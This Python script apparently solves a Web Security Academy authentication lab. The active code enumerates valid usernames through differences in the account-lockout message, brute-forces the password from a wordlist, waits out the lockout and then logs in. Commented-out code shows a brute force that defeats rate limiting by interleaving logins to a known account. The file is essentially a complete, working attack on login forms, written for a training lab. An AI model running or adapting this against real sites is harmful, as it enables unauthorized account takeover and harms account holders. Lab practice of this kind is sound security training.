import requests
from bs4 import BeautifulSoup
import time

s = requests.Session()

site = '0a8000dc04d8274981c011b6007d0080.web-security-academy.net'#'<FMI>.web-security-academy.net' 
login_url = f'''https://{site}/login'''
# lines = open("usernames.txt","r").readlines()#open("auth-lab-usernames","r").readlines()

# for user in lines:
#     target = user.strip()
#     logindata = {
#         'username' : target,
#         'password' : 'foo'
#     }
#     resp = s.post(login_url, data=logindata)
#     soup = BeautifulSoup(resp.text,'html.parser')
#     if 'username' not in soup.find('p', {'class':'is-warning'}).text:
#         print(f'username is {target}')
#         break

# lines = open("passwords.txt","r").readlines()
# count = 1
# defaultdata = {
#         'username' : 'wiener',
#         'password' : 'peter'
#     }
# for user in lines:
#     print(f"Attempt {count}: trying password '{user.strip()}'")
#     target = user.strip()
#     logindata = {
#         'username' : 'carlos',
#         'password' : target
#     }
    
#     # Try to log in as carlos
#     resp = s.post(login_url, data=logindata)
#     soup = BeautifulSoup(resp.text,'html.parser')
    
#     # Check if login was successful (no warning message)
#     if soup.find('p', {'class':'is-warning'}) == None:
#         print(f'SUCCESS! Password is: {target}')
#         s.get(f'https://{site}/my-account?id=carlos')
#         break
    
#     # Login failed, reset the lockout counter by logging in as wiener
#     print("Failed, resetting lockout counter...")
#     s.post(login_url, data=defaultdata)
#     count+=1

import time

def try_target(username):
    """
    Attempt to login 6 times with a bogus password.
    If username is invalid: always returns "Invalid username or password"
    If username is valid: returns "You have made too many incorrect login attempts" after 5 attempts
    """
    logindata = {
        'username': username,
        'password': 'foo'
    }
    for i in range(6):
        resp = s.post(login_url, data=logindata)
    
    return resp.text

# Step 1: Find valid username
print("=" * 50)
print("STEP 1: Finding valid username...")
print("=" * 50)

usernames = open("usernames.txt", "r").readlines()
valid_username = None

for user in usernames:
    username = user.strip()
    print(f"Testing username: {username}")
    
    response_text = try_target(username)
    soup = BeautifulSoup(response_text, 'html.parser')
    warning = soup.find('p', {'class': 'is-warning'})
    
    if warning and 'too many incorrect login attempts' in warning.text.lower():
        print(f"✓ FOUND valid username: {username}")
        valid_username = username
        break
    else:
        print(f"  Invalid username (got standard error message)")

if not valid_username:
    print("ERROR: Could not find valid username!")
    exit(1)

# Step 2: Find correct password
print("\n" + "=" * 50)
print(f"STEP 2: Finding password for user '{valid_username}'...")
print("=" * 50)

passwords = open("passwords.txt", "r").readlines()
correct_password = None

for pwd in passwords:
    password = pwd.strip()
    print(f"Testing password: {password}")
    
    logindata = {
        'username': valid_username,
        'password': password
    }
    resp = s.post(login_url, data=logindata)
    soup = BeautifulSoup(resp.text, 'html.parser')
    warning = soup.find('p', {'class': 'is-warning'})
    
    # If no warning message, password is correct!
    if warning is None:
        print(f"✓ FOUND correct password: {password}")
        correct_password = password
        break
    else:
        print(f"  Incorrect (got: {warning.text.strip()})")

if not correct_password:
    print("ERROR: Could not find correct password!")
    exit(1)

# Step 3: Wait for lockout to expire and login
print("\n" + "=" * 50)
print("STEP 3: Waiting 60 seconds for account lockout to expire...")
print("=" * 50)
time.sleep(60)

print("Attempting login...")
logindata = {
    'username': valid_username,
    'password': correct_password
}
resp = s.post(login_url, data=logindata)

# Access My Account page to solve the lab
print("Accessing My Account page...")
my_account_resp = s.get(f'https://{site}/my-account?id={valid_username}')

if 'Update email' in my_account_resp.text or 'my-account' in my_account_resp.url:
    print("\n" + "=" * 50)
    print("SUCCESS! Lab solved!")
    print(f"Username: {valid_username}")
    print(f"Password: {correct_password}")
    print("=" * 50)
else:
    print("Login may have failed. Check the response.")
    print(resp.text[:500])